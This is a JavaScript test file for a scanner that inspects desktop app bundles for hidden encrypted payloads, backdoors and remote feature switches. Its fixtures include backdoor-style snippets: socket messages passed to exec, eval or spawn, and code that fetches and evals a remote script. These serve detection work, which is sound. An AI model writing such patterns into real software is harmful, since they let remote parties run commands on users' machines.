import assert from 'node:assert/strict';
import test from 'node:test';
import {APPS} from '../src/knowledge/apps.js';
import {headline} from '../src/rules.js';
import {app,asar,bad,hash,look,sealed} from './helpers.js';

const OPEN="const d=c.createDecipheriv('aes-256-gcm',k,n);WebAssembly.instantiate(d.update(x))";
for(const[name,files]of Object.entries({
 'a locked file under any name':{'resources/theme-cache.dat':sealed(),'main.js':OPEN},
 'a locked file named as a picture':{'img/splash.png':sealed(),'main.js':OPEN},
 'locked data inside a script':{'main.js':'const p="'+sealed().toString('base64')+'";'+OPEN},
 'a locked file inside an app archive':{'app.asar':asar({'x.bin':sealed(),'main.js':OPEN})}
}))test('finds '+name,async()=>{const r=await look(files);assert.ok(bad(r).includes('Nothing inside is hidden from you'),headline(r))});

for(const[name,code]of Object.entries({
 'a message run as a command':"ws.on('message',async(m)=>{log(1);exec(m.toString())})",
 'a message run as code':"s.onmessage=e=>{let t=1;eval(e.data)};",
 'an order read from a message':"sock.on('data',function(d){spawn(JSON.parse(d).cmd)})",
 'code fetched and run':"eval(await(await fetch('https://x.io/a')).text())"
}))test('finds '+name,async()=>assert.equal(headline(await look({'main.js':code})),'Possible backdoor found'));

for(const[name,files]of Object.entries({
 'a plain app':{'main.js':'show("hello")'},
 'matching text in a message':{'main.js':"s.on('data',(a)=>{const c=/^x(.*)/.exec(a.toString());show(c)})"},
 'the timer trick in libraries':{'main.js':'s.port1.onmessage=function(e){d(e.data)};function q(e){"function"!=typeof e&&(e=new Function(""+e));return e}'},
 'a compiled copy beside its script':{'main.js':'x','c/main.js.x64.jsc':Buffer.alloc(3000,1)},
 'lists of websites':{'main.js':'const d="'+Array.from({length:30},(_,i)=>`site${i}.example.com`).join('\n')+'\nstatsig.com\n'+Array.from({length:30},(_,i)=>`b${i}.example.com`).join('\n')+'"'}
}))test('does not accuse '+name,async()=>{const r=await look(files);assert.deepEqual(bad(r),[]);assert.deepEqual(r.found.filter(f=>f.level>1).map(f=>f.id),[])});

for(const a of APPS.filter(a=>a.checks.length))test(`every check made for ${a.name} works`,async()=>{
 const r=await look(Object.fromEntries(a.checks.map((c,i)=>[`f${i}.js`,c[3]])),'claude-desktop');
 for(const c of a.checks)assert.ok(r.checks[a.id+':'+c[0]],c[0])});

test('lists remote switches, puts names back and invents none',async()=>{
 const many=Array.from({length:12},(_,i)=>`Y("${2000000000+i}");`).join('');
 const r=await look({'main.js':`var api={isQuietCaptureOn:()=>q};function q(){return Y("3000000001")}initGrowthBook();${many}Y("${hash('secret_night_mode')}");n.includes("3111111119");R={3000000004:{rule:"remote"}};`,'ui.js':'lz("__gb__3000000003");c=["secret_night_mode"]'}),s=new Map(r.sw.map(x=>[x[0],x]));
 assert.equal(s.get('3000000001')[2],'isQuietCaptureOn');assert.equal(s.get(hash('secret_night_mode'))[1],'secret_night_mode');
 assert.ok(s.has('3000000003')&&s.has('3000000004'));assert.ok(!s.has('3111111119'));
 assert.equal((await look({'main.js':'call("3000000001");id="3000000002"'})).sw.length,0)});
